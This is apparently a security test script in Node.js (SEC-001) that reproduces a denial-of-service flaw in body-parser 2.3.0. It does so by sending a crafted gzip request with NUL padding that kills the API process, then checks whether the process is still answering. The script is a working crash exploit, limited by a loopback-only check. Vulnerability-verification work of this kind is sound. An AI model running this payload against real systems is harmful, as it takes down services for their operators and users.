// SEC-001: one anonymous request with a gzip body followed by NUL padding and
// more bytes terminates the API process (body-parser 2.3.0, GHSA-27r3-jxmh-p828).
// usage: node SEC-001.mjs http://127.0.0.1:PORT
//   works against the API directly or against nginx in front of it.
//   exit 1 = defect present (the process stopped answering), 0 = absent.
//   No account or data needed. WARNING: it really kills the target process.
import zlib from 'node:zlib';
import net from 'node:net';

const base = new URL(process.argv[2] ?? 'http://127.0.0.1:3345');
if (base.hostname !== '127.0.0.1') throw new Error('loopback only');
const sleep = (ms) => new Promise((f) => setTimeout(f, ms));
// Goes through the same entry point as the attack (nginx or the API).
const alive = async () => {
  try { return (await fetch(new URL('/api/v1/maintenance', base), { signal: AbortSignal.timeout(2000) })).status === 200; } catch { return false; }
};

function attack() {
  const frame = Buffer.concat([zlib.gzipSync('{}'), Buffer.alloc(4)]);
  const parts = [frame, Buffer.alloc(32 * 1024, 0x41), Buffer.alloc(128 * 1024, 0x42), Buffer.alloc(1024, 0x43)];
  const total = parts.reduce((n, p) => n + p.length, 0);
  return new Promise((resolve) => {
    const sock = net.connect(Number(base.port), '127.0.0.1');
    let out = '';
    sock.on('data', (d) => (out += d));
    sock.on('error', () => {});
    sock.on('connect', async () => {
      sock.write(`POST /api/v1/any-path HTTP/1.1\r\nHost: ${base.host}\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: ${total}\r\nConnection: keep-alive\r\n\r\n`);
      for (const p of parts) { if (sock.destroyed) break; sock.write(p); await sleep(0); }
      await sleep(700);
      sock.destroy();
      resolve(out.split('\r\n')[0] || '(no response)');
    });
  });
}

if (!(await alive())) { console.error('target is not answering before the test'); process.exit(2); }
const status = await attack();
let dead = false;
for (let i = 0; i < 5 && !dead; i++) { await sleep(150); dead = !(await alive()); }
console.log(JSON.stringify({ anonymousRequestStatus: status, apiAnsweringAfter: !dead }));
console.log(dead ? 'DEFECT PRESENT: the API process died' : 'defect not reproduced');
process.exit(dead ? 1 : 0);
